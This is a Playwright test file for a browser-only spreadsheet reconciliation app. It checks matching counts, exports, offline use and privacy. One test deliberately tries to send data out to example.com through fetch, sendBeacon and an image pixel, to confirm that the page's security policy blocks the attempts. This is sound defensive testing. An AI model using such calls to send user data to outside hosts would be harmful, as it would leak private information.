import { readFileSync } from "node:fs";
import { join } from "node:path";
import { expect, test, type Page } from "@playwright/test";
import readXlsx from "read-excel-file/node";
import { TASKS } from "../src/lib/tasks";
import { expectedSummary, SAMPLE_DIR } from "./helpers";

const BUCKETS = ["matched", "matched_diff", "grouped", "review", "only_a", "only_b"] as const;

async function counts(page: Page) {
  const out: Record<string, number> = {};
  for (const k of BUCKETS) out[k] = Number((await page.getByTestId(`count-${k}`).textContent())!.replace(/,/g, ""));
  return out;
}

function trackErrors(page: Page) {
  const errors: string[] = [];
  page.on("pageerror", (e) => errors.push(e.message));
  page.on("console", (m) => m.type() === "error" && errors.push(m.text()));
  return errors;
}

test("landing page runs the live demo without errors", async ({ page }) => {
  const errors = trackErrors(page);
  await page.goto("/");
  await expect(page.getByRole("heading", { level: 1 })).toContainText("Two spreadsheets in.");
  const demo = page.getByTestId("landing-demo");
  await expect(demo).toContainText("2 rows in A add up to 7,500.00 (exact)");
  await expect(demo).toContainText("computed live in your browser");
  expect(errors).toEqual([]);
});

for (const preset of ["payments-invoices", "bank-reconciliation", "payouts-orders", "missing-rows", "names", "versions"] as const) {
  test(`sample run matches the engine: ${preset}`, async ({ page }) => {
    const errors = trackErrors(page);
    const expected = await expectedSummary(preset);
    await page.goto(`/app/?preset=${preset}&sample=1`);
    await page.getByTestId("run").click();
    await expect(page.getByTestId("results-grid").or(page.getByText("Nothing here."))).toBeVisible();
    const got = await counts(page);
    for (const k of BUCKETS) expect(got[k], k).toBe(expected[k]);
    expect(errors).toEqual([]);
  });
}

test("user files never leave the browser", async ({ page }) => {
  await page.goto("/app/?preset=missing-rows");
  await page.waitForLoadState("networkidle");
  const origin = new URL(page.url()).origin;
  const requests: { method: string; url: string; body: string | null }[] = [];
  page.on("request", (r) => requests.push({ method: r.method(), url: r.url(), body: r.postData() }));
  const secret = "ZETA-CONFIDENTIAL-4471";
  await page.getByTestId("input-a").setInputFiles({
    name: "ledger.csv",
    mimeType: "text/csv",
    buffer: Buffer.from(`Customer ID,Name\nC-1001,${secret}\nC-1002,Bravo\nC-1003,Charlie\n`),
  });
  await page.getByTestId("input-b").setInputFiles({
    name: "crm.csv",
    mimeType: "text/csv",
    buffer: Buffer.from(`customer id,full name\nc1001,${secret}\nC-1003,Charlie\nC-1009,Delta\n`),
  });
  await page.getByTestId("run").click();
  await expect(page.getByTestId("count-matched")).toHaveText("2");
  await expect(page.getByTestId("count-only_a")).toHaveText("1");
  await expect(page.getByTestId("count-only_b")).toHaveText("1");
  // The page may prefetch its own pages (GET/HEAD, no body). Nothing may carry data or go elsewhere.
  expect(requests.filter((r) => r.url.includes(secret) || (r.body ?? "").includes(secret))).toEqual([]);
  expect(requests.filter((r) => r.body !== null || !["GET", "HEAD"].includes(r.method))).toEqual([]);
  expect(requests.filter((r) => !r.url.startsWith(origin))).toEqual([]);
});

test("works offline once the page has loaded", async ({ page, context }) => {
  await page.goto("/app/?preset=payments-invoices");
  await page.waitForLoadState("networkidle");
  await context.setOffline(true);
  await page.getByTestId("input-a").setInputFiles(join(SAMPLE_DIR, "invoices.xlsx"));
  await page.getByTestId("input-b").setInputFiles(join(SAMPLE_DIR, "payments.csv"));
  await page.getByTestId("run").click();
  await expect(page.getByTestId("results-grid")).toBeVisible();
  const expected = await expectedSummary("payments-invoices");
  expect((await counts(page)).grouped).toBe(expected.grouped);
});

test("skips metadata lines at the top of a bank export", async ({ page }) => {
  await page.goto("/app/?preset=missing-rows");
  await page.getByTestId("input-a").setInputFiles({
    name: "bank.csv",
    mimeType: "text/csv",
    buffer: Buffer.from("Statement of account,,\nPeriod: April 2026,,\n\nRef No,Narration,Amount\nR-1,One,10\nR-2,Two,20\n"),
  });
  await expect(page.getByTestId("drop-a")).toContainText("2 rows · 3 columns · header found on line 4");
});

test("exports an Excel workbook with one tab per result", async ({ page }) => {
  await page.goto("/app/?preset=payments-invoices&sample=1");
  await page.getByTestId("run").click();
  await expect(page.getByTestId("results-grid")).toBeVisible();
  const [download] = await Promise.all([page.waitForEvent("download"), page.getByTestId("export").click()]);
  expect(download.suggestedFilename()).toMatch(/^samesame-payments-invoices-\d{4}-\d{2}-\d{2}\.xlsx$/);
  const path = await download.path();
  const sheets = await readXlsx(readFileSync(path!));
  expect(sheets.map((s) => s.sheet)).toEqual([
    "Summary", "Matched", "Matched with differences", "Grouped", "Needs review", "Only in Invoices", "Only in Payments",
  ]);
  const summary = sheets[0].data.map((r) => r.join(" | ")).join("\n");
  expect(summary).toContain("Input fingerprint (SHA-256)");
  expect(summary).toMatch(/[0-9a-f]{64}/);
});

test("review decisions update the counts", async ({ page }) => {
  await page.goto("/app/?preset=names&sample=1");
  await page.getByTestId("run").click();
  await page.getByTestId("tile-review").click();
  const before = await counts(page);
  test.skip(before.review === 0, "sample has nothing to review");
  const grid = page.getByTestId("results-grid");
  await grid.getByRole("button", { name: "Accept" }).first().click();
  await expect(page.getByTestId("count-review")).toHaveText(String(before.review - 1));
  const after = await counts(page);
  expect(after.review).toBe(before.review - 1);
  expect(after.matched + after.matched_diff).toBe(before.matched + before.matched_diff + 1);
  await page.getByTestId("tile-matched").click();
  await page.getByTestId("undo").click();
  await expect.poll(() => counts(page)).toEqual(before);
});

test("saved recipes are offered for matching files", async ({ page }) => {
  await page.goto("/app/?preset=payouts-orders&sample=1");
  await page.getByTestId("run").click();
  await page.getByLabel("Recipe name").fill("Gateway vs shop");
  await page.getByTestId("save-recipe").click();
  await expect(page.getByTestId("notice")).toContainText('Saved recipe "Gateway vs shop"');
  await page.goto("/app/?preset=payouts-orders&sample=1");
  await expect(page.getByLabel("Apply recipe")).toContainText("Gateway vs shop");
});

test("editing column pairs changes the result", async ({ page }) => {
  await page.goto("/app/?preset=versions&sample=1");
  await expect(page.getByTestId("pair-row")).toHaveCount(5);
  await page.getByRole("button", { name: /Remove pair Salary/ }).click();
  await page.getByTestId("run").click();
  const without = await counts(page);
  const full = await expectedSummary("versions");
  expect(without.matched_diff).toBeLessThan(full.matched_diff);
});

for (const t of TASKS) {
  test(`task page works: ${t.slug}`, async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(`/${t.slug}/`);
    await expect(page.getByRole("heading", { level: 1 })).toHaveText(t.title);
    await page.getByTestId("load-sample").click();
    await page.getByTestId("run").click();
    await expect(page.getByTestId("tile-matched")).toBeVisible();
    expect(errors).toEqual([]);
  });
}

test("privacy page explains how to verify", async ({ page }) => {
  await page.goto("/privacy/");
  await expect(page.getByRole("heading", { level: 1 })).toContainText("Privacy");
  await expect(page.getByText("switch off Wi-Fi")).toBeVisible();
});

test("reads legacy .xls and HTML saved as .xls", async ({ page }) => {
  const errors = trackErrors(page);
  await page.goto("/app/?preset=missing-rows");
  await page.getByTestId("input-a").setInputFiles(join(import.meta.dirname, "..", "src", "lib", "io", "__tests__", "fixtures", "workbook.xls"));
  await expect(page.getByTestId("format-a")).toHaveText("Read as Excel 97–2003 workbook (.xls)");
  // The largest visible sheet is chosen; the hidden sheet is labelled.
  await expect(page.getByTestId("drop-a").getByLabel("Sheet")).toHaveValue("Long");
  await expect(page.getByTestId("drop-a").getByRole("option", { name: "Hidden (hidden)" })).toHaveCount(1);
  const rows = Array.from({ length: 30 }, (_, i) => `<tr><td>R${String(i * 3).padStart(5, "0")}</td><td>${i}</td></tr>`).join("");
  await page.getByTestId("input-b").setInputFiles({
    name: "bank.xls",
    mimeType: "application/vnd.ms-excel",
    buffer: Buffer.from(`<html><body><table><tr><th>Ref</th><th>Qty</th></tr>${rows}</table></body></html>`),
  });
  await expect(page.getByTestId("format-b")).toHaveText("Read as HTML table saved as .xls");
  await page.getByTestId("run").click();
  await expect(page.getByTestId("count-matched")).toHaveText("30");
  await expect(page.getByTestId("count-only_a")).toHaveText("971");
  expect(errors).toEqual([]);
});

test("refuses a PDF with advice", async ({ page }) => {
  await page.goto("/app/?preset=missing-rows");
  await page.getByTestId("input-a").setInputFiles({ name: "statement.pdf", mimeType: "application/pdf", buffer: Buffer.from("%PDF-1.7\n%...") });
  await expect(page.getByTestId("drop-a").getByRole("alert")).toContainText("Download the statement or report as Excel or CSV");
});

test("the browser itself refuses connections to other sites", async ({ page }) => {
  await page.goto("/app/");
  const policy = await page.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute("content");
  expect(policy).toContain("connect-src 'self'");
  const blocked = await page.evaluate(
    () =>
      new Promise<string[]>((resolve) => {
        const seen: string[] = [];
        document.addEventListener("securitypolicyviolation", (e) => seen.push(e.effectiveDirective));
        fetch("https://example.com/upload", { method: "POST", body: "secret" }).catch(() => undefined);
        navigator.sendBeacon("https://example.com/beacon", "secret");
        new Image().src = "https://example.com/pixel.png?secret";
        setTimeout(() => resolve([...new Set(seen)].sort()), 1500);
      }),
  );
  expect(blocked).toEqual(["connect-src", "img-src"]);
});

test("opens and works with no connection after the first visit", async ({ page, context }) => {
  const errors = trackErrors(page);
  await page.goto("/app/?preset=payments-invoices");
  await page.evaluate(() => navigator.serviceWorker.ready);
  await page.reload();
  await expect.poll(() => page.evaluate(() => !!navigator.serviceWorker.controller)).toBe(true);
  await context.setOffline(true);
  await page.goto("/app/?preset=bank-reconciliation&sample=1");
  await expect(page.getByTestId("drop-b")).toContainText("Read as HTML table saved as .xls");
  await page.getByTestId("run").click();
  await expect(page.getByTestId("results-grid")).toBeVisible();
  await page.goto("/privacy/");
  await expect(page.getByRole("heading", { level: 1 })).toContainText("Privacy");
  expect(errors.filter((e) => !/ERR_INTERNET_DISCONNECTED|Failed to load resource/.test(e))).toEqual([]);
});
